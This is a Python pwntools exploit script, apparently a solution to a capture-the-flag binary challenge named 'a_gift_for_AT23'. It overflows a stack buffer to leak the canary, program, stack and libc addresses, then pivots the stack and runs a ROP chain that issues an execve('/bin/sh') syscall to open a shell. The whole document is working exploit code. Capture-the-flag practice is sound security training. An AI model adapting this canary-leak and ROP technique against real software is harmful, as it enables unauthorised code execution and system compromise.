#!/usr/bin/env python3
from pwn import *

exe = ELF('./a_gift_for_AT23_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
# ld = ELF('./ld-linux-x86-64.so.2', checksec=False)
context.binary = exe

info = lambda msg: log.info(msg)
s = lambda data, proc=None: proc.send(data) if proc else p.send(data)
sa = lambda msg, data, proc=None: proc.sendafter(msg, data) if proc else p.sendafter(msg, data)
sl = lambda data, proc=None: proc.sendline(data) if proc else p.sendline(data)
sla = lambda msg, data, proc=None: proc.sendlineafter(msg, data) if proc else p.sendlineafter(msg, data)
sn = lambda num, proc=None: proc.send(str(num).encode()) if proc else p.send(str(num).encode())
sna = lambda msg, num, proc=None: proc.sendafter(msg, str(num).encode()) if proc else p.sendafter(msg, str(num).encode())
sln = lambda num, proc=None: proc.sendline(str(num).encode()) if proc else p.sendline(str(num).encode())
slna = lambda msg, num, proc=None: proc.sendlineafter(msg, str(num).encode()) if proc else p.sendlineafter(msg, str(num).encode())

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript="""
            b *main
            
        """)
        

if args.REMOTE:
    p = remote('host', 1337)
else:
    p = process(exe.path)

GDB()



payload = b'A'*25
sa(b'> ',payload)
p.recvuntil(b'A'*25)
canary_leak = u64(b'\x00'+p.recv(7))
info(b'CANARY LEAK :'+ hex(canary_leak).encode())

ret = 0x00000000000289fe+ libc.address


payload = b'A'*24
payload += p64(canary_leak)
payload += b'B'*8
payload += b'\xa2'
sa(b'> ',payload)

payload = b'A'*0x28
sa(b'> ',payload)

p.recvuntil(b'A'*0x28)
exe_leak = u64(p.recvline()[:-1]+b'\x00\x00')
info(b'EXE LEAK: '+ hex(exe_leak).encode())

exe_main= exe_leak- 0x0e 
payload = b'A'*0x18
payload += p64(canary_leak)
payload += b'A'*8
payload += p64(exe_main)
sa(b'> ',payload)



payload = b'A'*0x40
sa(b'> ',payload)
p.recvuntil(b'A'*0x40)
stack_leak = u64(p.recvline()[:-1]+b'\x00\x00')
info(b'STACK_LEAK: '+ hex(stack_leak).encode())
fake_rbp = stack_leak -0xc0 

payload = b'A'*24

payload += p64(canary_leak)
payload += p64(fake_rbp)
payload += p64(exe_main -2)
payload += p64(fake_rbp)
payload += p64(exe_main-0x89)
sa(b'> ',payload)

payload = b'A'*0x18
payload += p64(canary_leak)
payload += p64(fake_rbp)
payload += p64(exe_main)
sa(b'> ',payload)

payload = b'A'*0x40
sa(b'> ',payload)

p.recvuntil(b'A'*0x40)
libc_leak = u64(p.recvline()[:-1]+b'\x00\x00')
libc.address= libc_leak - 0x2a641
info(b'LIBC LEAK :'+ hex(libc_leak ).encode())
info(b'LIBC BASE :'+ hex(libc.address ).encode())
one_gadget = 0x11d7aa+libc.address
syscall = 0x0000000000028902+ libc.address
pop_rax = 0x00000000000e5a07+libc.address
pop_rdi = 0x000000000003d61d + libc.address
pop_rdx= 0x00000000000e837d+libc.address
pop_rsi =0x000000000005c387+libc.address
leave_ret = 0x0000000000029bc9 + libc.address



pop_rbp= 0x0000000000028a8d+libc.address
fake_rbp_2 = exe_leak + 0x3d78 +0x460
payload = b'A'*0x18
payload += p64(canary_leak)
payload += p64(fake_rbp_2)
payload += p64(pop_rax)
payload += p64(fake_rbp_2)
payload += p64(exe_main-0x71)
sa(b'> ',payload)


#dieu kien rbp vua co mot dia chi chua no vua co the lap lai ko can anti canary

payload = p64(fake_rbp_2)
payload += p64(pop_rdi)
payload += p64(fake_rbp_2-0x10)
payload += p64(pop_rsi)
payload +=p64(0)
payload += p64(pop_rax)
payload += p64(0x3b)
payload += p64(syscall)

s(payload)


payload =b'A'*0x10
payload += b'/bin/sh\x00'
payload +=p64(canary_leak)
s(payload)
p.interactive()
